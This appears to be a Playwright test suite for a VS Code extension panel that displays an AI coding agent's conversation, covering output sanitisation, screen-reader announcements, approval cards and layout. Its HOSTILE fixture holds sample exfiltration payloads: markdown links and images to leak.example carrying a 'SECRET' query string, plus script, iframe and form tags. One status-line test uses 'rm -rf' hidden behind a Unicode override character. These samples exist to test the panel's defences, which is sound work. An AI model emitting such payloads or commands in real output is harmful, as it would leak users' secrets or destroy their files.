// The page itself (PLAN §3.5, §4.13): it is not trusted with anything that matters, follows nothing by itself, asks
// for nothing but its own files, and applies nothing from the host it cannot read; it announces what a screen reader
// needs once (and not the history), and nothing moves.
import { expect, test } from '@playwright/test'
import type { PanelState } from '../../src/shared/model.ts'
import { answer, approval, base, conversation, finishedTurn, fixture, FIXTURES, question, user } from './fixtures.ts'
import { openPanel } from './harness.ts'
import { DARK, DEJAVU } from './themes.ts'

test.use({ viewport: { width: 320, height: 900 } })

const HOSTILE = [
  '[a link](https://leak.example/?d=SECRET) and [a file](src/net/retry.ts#L40) and [js](javascript:alert(1))',
  '![a picture](https://leak.example/p.png?d=SECRET)',
  '<a href="https://leak.example/">raw</a> <img src="https://leak.example/i.png"> <script>window.__pwned = 1</script>',
  '<iframe src="https://leak.example/"></iframe> <form action="https://leak.example/"><button>Go</button></form>',
].join('\n\n')

test('what the model writes is never an address the page follows, a picture it loads, or HTML it runs', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  await panel.state(base({ conversation: conversation([...finishedTurn(), answer(HOSTILE)]) }))
  await expect(page.locator('.answer').last()).toContainText('a link')
  expect(await page.locator('body [href], body a, body img, body iframe, body form, body script:not([nonce])').count()).toBe(0)
  expect(await page.evaluate(() => (window as unknown as { __pwned?: number }).__pwned)).toBeUndefined()
  // A web link only asks the host, which shows the whole address in VS Code's own dialog first.
  await page.getByRole('link', { name: 'a link' }).click()
  await page.getByRole('link', { name: 'a file' }).click()
  expect(await panel.intents()).toEqual([
    { type: 'openLink', href: 'https://leak.example/?d=SECRET' },
    { type: 'openFile', path: 'src/net/retry.ts', line: 40 },
  ])
  expect(panel.refused).toEqual([])
  expect(await panel.violations()).toEqual([])
})

test('no state of any fixture draws an address, a picture or a frame', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  for (const each of FIXTURES) {
    await panel.state(each.state)
    expect(await page.locator('body [href], body [src]:not(script), body img, body iframe, body form').count(), each.name).toBe(0)
  }
  expect(panel.refused).toEqual([])
})

test('the status line is announced once when its phase begins, not as its clock and numbers move', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  const reading = fixture('reading')
  await panel.state(reading)
  const region = page.locator('[role="status"][aria-live="polite"]')
  await expect(region).toHaveText(reading.status?.text ?? '')
  // The numbers move: the region keeps what it said.
  await panel.patch([{ op: 'set', key: 'status', value: { ...(reading.status as NonNullable<PanelState['status']>), text: 'Reading the prompt: about 15,000 of 20,100 tokens · about 26 s left', progress: { done: 15_000, total: 20_100 } } }])
  await expect(page.locator('.status')).toContainText('15,000')
  await expect(region).toHaveText(reading.status?.text ?? '')
  // A new phase is said.
  await panel.patch([{ op: 'set', key: 'status', value: { phase: 'thinking', text: 'Thinking', since: undefined, progress: undefined, note: undefined, tone: 'info', actions: [] } }])
  await expect(region).toHaveText('Thinking')
  // The visible line is not itself a live region: its clock would be read every second.
  expect(await page.locator('.status[aria-live], .status [aria-live]').count()).toBe(0)
})

test('an approval that arrives is announced at once; finished sentences of the answer are announced, not every token', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  const items = finishedTurn()
  await panel.state(base({ conversation: conversation(items, { running: true }) }))
  const polite = page.locator('[aria-live="polite"]:not([role])')
  const assertive = page.locator('[aria-live="assertive"]')
  // What was there when the page drew it is not read out again.
  await expect(polite).toHaveText('')
  const writing = answer('The timer is cleared in finally', { streaming: true })
  await panel.patch([{ op: 'upsert', item: writing, index: items.length }])
  await panel.patch([{ op: 'append', id: writing.id, text: ' now. The version 3.5 test' }])
  // Said to be the agent's words, once for the answer.
  await expect(polite).toHaveText('The agent writes: The timer is cleared in finally now.')
  await panel.patch([{ op: 'append', id: writing.id, text: ' passes too' }])
  await expect(polite).toHaveText('The agent writes: The timer is cleared in finally now.')
  await panel.patch([{ op: 'upsert', item: { ...writing, text: 'The timer is cleared in finally now. The version 3.5 test passes too', streaming: false }, index: items.length }])
  await expect(polite).toHaveText('The version 3.5 test passes too')
  const card = approval()
  await panel.patch([{ op: 'upsert', item: card, index: items.length + 1 }])
  await expect(assertive).toHaveText('The agent wants to run a command outside the sandbox. The card is in the conversation; nothing runs until you answer.')
  // It is brought into view from its top, and the focus stays where it was.
  await expect(page.locator('.approval .approval-heading')).toBeInViewport()
})

const POLITE = '[aria-live="polite"]:not([role])'

test('older messages loaded above, and another session opened, are not read out; what is written after is', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  const recent = [user('And now?', { turn: 5 }), answer('Recent answer.', { turn: 5 })]
  await panel.state(base({ conversation: conversation(recent, { hasOlder: true, running: true }) }))
  const polite = page.locator(POLITE)
  await expect(polite).toHaveText('')
  const older = finishedTurn()
  await panel.patch([...older.map((item, index) => ({ op: 'upsert' as const, item, index })), { op: 'meta', value: { ...(({ items: _items, ...meta }) => meta)(conversation(recent, { running: true })), hasOlder: false } }])
  await expect(page.locator('.answer')).toHaveCount(4)
  await page.waitForTimeout(200)
  await expect(polite).toHaveText('')
  // Another session: its history is a first draw.
  await panel.patch([{ op: 'conversation', value: conversation(finishedTurn(), { sessionId: 'session-2', running: true }) }])
  await page.waitForTimeout(200)
  await expect(polite).toHaveText('')
  // An answer that arrives whole, after what was seen, is read.
  const count = finishedTurn().length
  await panel.patch([{ op: 'upsert', item: answer('All done here.', { turn: 2 }), index: count }])
  await expect(polite).toHaveText('The agent writes: All done here.')
})

test('the conversation says how many rows it has only once it has them all', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  await panel.state(base({ conversation: conversation(finishedTurn(), { hasOlder: true }) }))
  const rows = page.locator('[role="feed"] > [role="article"]')
  await expect(rows.first()).toHaveAttribute('aria-setsize', '-1')
  await panel.state(base({ conversation: conversation(finishedTurn()) }))
  await expect(rows.first()).toHaveAttribute('aria-setsize', String(await rows.count()))
})

test('the status line is announced again when its words say something new: the server reading the conversation again', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  await panel.state(fixture('reading'))
  const region = page.locator('[role="status"][aria-live="polite"]')
  await expect(region).toHaveText(fixture('reading').status?.text ?? '')
  const again = fixture('reading-again').status
  await panel.patch([{ op: 'set', key: 'status', value: again }])
  await expect(region).toHaveText(again?.text ?? '')
})

test('the command of the status line is drawn as code, its backticks are not shown, and its hidden characters are named', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  const running = fixture('running-tool')
  await panel.state(running)
  await expect(page.locator('.status-text code')).toHaveText('npm test -- net.test.ts')
  await expect(page.locator('.status-text')).not.toContainText('`')
  await expect(page.locator('[role="status"][aria-live="polite"]')).toHaveText('Running npm test -- net.test.ts')
  await panel.patch([{ op: 'set', key: 'status', value: { ...(running.status as NonNullable<PanelState['status']>), text: 'Running `rm -rf ./build\u202E`' } }])
  await expect(page.locator('.status-text code')).toHaveText('rm -rf ./build⟨U+202E⟩')
})

test('a notice that is not an error is announced once, when it comes', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  await panel.state(fixture('done'))
  const log = page.getByRole('log', { name: 'Notices' })
  const elsewhere = { id: 'elsewhere:s2', tone: 'warning' as const, text: 'Another session in this folder is waiting for your OK.', actions: [] }
  await panel.patch([{ op: 'set', key: 'notices', value: [elsewhere] }])
  await expect(log).toHaveText(elsewhere.text)
  const info = { id: 'info:1', tone: 'info' as const, text: 'Connected to the agent again.', actions: [] }
  await panel.patch([{ op: 'set', key: 'notices', value: [elsewhere, info] }])
  await expect(log).toHaveText(info.text)
  // An error is an alert of its own, not said twice.
  await panel.patch([{ op: 'set', key: 'notices', value: [elsewhere, info, { id: 'e', tone: 'error', text: 'Run Doctor could not open a terminal.', actions: [] }] }])
  await expect(page.getByRole('alert')).toHaveText(/Run Doctor could not open a terminal/)
  await expect(log).toHaveText(info.text)
})

test('a notice whose words change is said again', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  await panel.state(fixture('done'))
  const log = page.getByRole('log', { name: 'Notices' })
  await panel.patch([{ op: 'set', key: 'notices', value: [{ id: 'n', tone: 'warning', text: 'Connecting again in 8 s.', actions: [] }] }])
  await expect(log).toHaveText('Connecting again in 8 s.')
  await panel.patch([{ op: 'set', key: 'notices', value: [{ id: 'n', tone: 'warning', text: 'The agent is not answering.', actions: [] }] }])
  await expect(log).toHaveText('The agent is not answering.')
})

test('a card that could not be answered here is said again, in a sentence, when it can', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  const items = finishedTurn()
  await panel.state(base({ conversation: conversation(items, { running: true }) }))
  const assertive = page.locator('[aria-live="assertive"]')
  const card = approval({ callKnown: false, answerable: false })
  await panel.patch([{ op: 'upsert', item: card, index: items.length }])
  await expect(assertive).toHaveText('The agent asks for your OK. Fieldbook has not seen the call yet.')
  await panel.patch([{ op: 'upsert', item: { ...card, callKnown: true, answerable: true }, index: items.length }])
  await expect(assertive).toHaveText('The card can be answered here now.')
})

test('cards that wait are each announced: two in one patch together, and a second with the same words as the first', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  const items = finishedTurn()
  await panel.state(base({ conversation: conversation(items, { running: true }) }))
  const assertive = page.locator('[aria-live="assertive"]')
  const first = approval()
  const asked = question()
  await panel.patch([
    { op: 'upsert', item: first, index: items.length },
    { op: 'upsert', item: asked, index: items.length + 1 },
  ])
  await expect(assertive).toHaveText('The agent wants to run a command outside the sandbox. The card is in the conversation; nothing runs until you answer. The agent asks you a question. The card is in the conversation.')
  await panel.patch([
    { op: 'upsert', item: { ...first, state: 'allowed', answerable: false }, index: items.length },
    { op: 'upsert', item: { ...asked, state: 'answered', answerable: false }, index: items.length + 1 },
  ])
  // The same words again: the region's node is a new one, so that it is said again.
  await assertive.evaluate((region) => region.firstElementChild?.setAttribute('data-said', 'yes'))
  const second = approval({ subject: 'curl https://example.com', subjectShown: 'curl https://example.com' })
  await panel.patch([{ op: 'upsert', item: second, index: items.length + 2 }])
  await expect(page.locator('.approval.waiting')).toHaveCount(1)
  await expect(assertive).toHaveText('The agent wants to run a command outside the sandbox. The card is in the conversation; nothing runs until you answer.')
  expect(await assertive.evaluate((region) => region.firstElementChild?.getAttribute('data-said'))).toBeNull()
})

test('a message from the host that does not have the shape of the state is not applied: the page asks for the whole state again', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  await panel.state(fixture('done'))
  await panel.raw({ type: 'state', seq: 2, state: { nonsense: true } } as never)
  await panel.raw({ type: 'patch', seq: 2, patches: [{ op: 'upsert', item: { kind: 'approval', id: 'a' }, index: 0 }] } as never)
  // Asked once, however many it cannot use arrive.
  expect((await panel.posted()).filter((message) => message.type === 'resync')).toHaveLength(1)
  await expect(page.locator('.title bdi')).toHaveText('Fix the flaky retry test')
  await expect(page.locator('.approval')).toHaveCount(0)
  // The whole state again: drawn, and patches follow it.
  await panel.raw({ type: 'state', seq: 10, state: fixture('running-tool') })
  await panel.raw({ type: 'patch', seq: 11, patches: [{ op: 'set', key: 'notices', value: [{ id: 'n', tone: 'info', text: 'Back again', actions: [] }] }] })
  await expect(page.locator('.panel-notices')).toContainText('Back again')
})

test('a patch that does not follow the last is not applied: the page asks for the whole state again', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  await panel.state(fixture('done'))
  await panel.raw({ type: 'patch', seq: 99, patches: [{ op: 'set', key: 'notices', value: [{ id: 'n', tone: 'info', text: 'Should not show', actions: [] }] }] })
  expect((await panel.posted()).at(-1)).toEqual({ type: 'resync' })
  await expect(page.getByText('Should not show')).toHaveCount(0)
})

test('the folder chosen after the page opened reaches it', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  await panel.state(fixture('done'))
  await panel.patch([{ op: 'set', key: 'folder', value: { path: '/home/you/other', name: 'other', several: true, roots: [] } }])
  await expect(page.locator('.folder-line')).toContainText('Folder: other')
})

test('nothing moves: no animation runs, with reduced motion asked for or not', async ({ page }) => {
  for (const reducedMotion of [true, false]) {
    const panel = await openPanel(page, DARK, { reducedMotion })
    for (const name of ['thinking', 'reading', 'running-tool']) {
      await panel.state(fixture(name))
      expect(await page.evaluate(() => document.getAnimations().length), name).toBe(0)
      // The bar is a determinate one: never the pulsing kind.
      expect(await page.locator('progress').count()).toBe(0)
    }
  }
})

test('with reduced motion asked for, no state has a transition, an animation or a smooth scroll anywhere', async ({ page }) => {
  const panel = await openPanel(page, DARK, { reducedMotion: true })
  const moving: string[] = []
  for (const each of FIXTURES) {
    await panel.state(each.state)
    const found = await page.evaluate(() =>
      [...document.querySelectorAll('*')].flatMap((element) => {
        const style = getComputedStyle(element)
        const timed = (value: string): boolean => value.split(',').some((part) => Number.parseFloat(part) > 0)
        const what: string[] = []
        if (timed(style.transitionDuration)) what.push(`transition ${style.transitionProperty}`)
        if (style.animationName !== 'none' && timed(style.animationDuration)) what.push(`animation ${style.animationName}`)
        if (style.scrollBehavior === 'smooth') what.push('smooth scrolling')
        return what.map((words) => `${element.tagName.toLowerCase()}.${element.className}: ${words}`)
      }),
    )
    moving.push(...found.map((line) => `${each.name}: ${line}`))
  }
  expect(moving).toEqual([])
})

test("where the system forces its own colours, the server's reading bar still shows how much is read", async ({ page }) => {
  const panel = await openPanel(page, DARK)
  await page.emulateMedia({ forcedColors: 'active' })
  await panel.state(fixture('reading'))
  const done = page.locator('.bar-done')
  await expect(done).toHaveCount(1)
  const [bar, track] = await Promise.all([done.evaluate((element) => getComputedStyle(element).backgroundColor), page.locator('.bar').evaluate((element) => getComputedStyle(element).backgroundColor)])
  expect(bar).not.toBe('rgba(0, 0, 0, 0)')
  expect(bar).not.toBe(track)
})

test('until the host speaks, the page says it is starting, and asks for the state', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  await expect(page.getByRole('status')).toHaveText('Fieldbook is starting…')
  expect(await panel.posted()).toEqual([{ type: 'ready' }])
})

test("the server's troubles offer the host's own next steps: Change server where it can't be reached, Open StartOS where Outcrop isn't answering", async ({ page }) => {
  const panel = await openPanel(page, DARK)
  await panel.state(fixture('server-off'))
  await page.locator('.status').getByRole('button', { name: 'Change server' }).click()
  await panel.state(fixture('not-outcrop'))
  await page.locator('.panel-notices').getByRole('button', { name: 'Open StartOS' }).click()
  // Only the action is sent: the address is the host's, never the page's.
  expect(await panel.intents()).toEqual([
    { type: 'action', action: 'changeServer' },
    { type: 'action', action: 'openStartos' },
  ])
})

for (const theme of [DARK, DEJAVU]) {
  for (const [name, button] of [
    ['server-off', 'Change server'],
    ['not-outcrop', 'Open StartOS'],
    ['first-run-change-server', 'Keep using your-server.local'],
  ] as const) {
    test(`${name}, 300 px wide${theme === DEJAVU ? ', in DejaVu Sans' : ''}: ${button} is whole and can be clicked, and nothing scrolls sideways`, async ({ page }) => {
      await page.setViewportSize({ width: 300, height: 700 })
      const panel = await openPanel(page, theme)
      await panel.state(fixture(name))
      const found = page.getByRole('button', { name: button })
      await found.scrollIntoViewIfNeeded()
      const box = await found.boundingBox()
      expect(box !== null && box.x >= 0 && box.x + box.width <= 300).toBe(true)
      await found.click({ trial: true })
      expect(await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth)).toBeLessThanOrEqual(0)
    })
  }
}
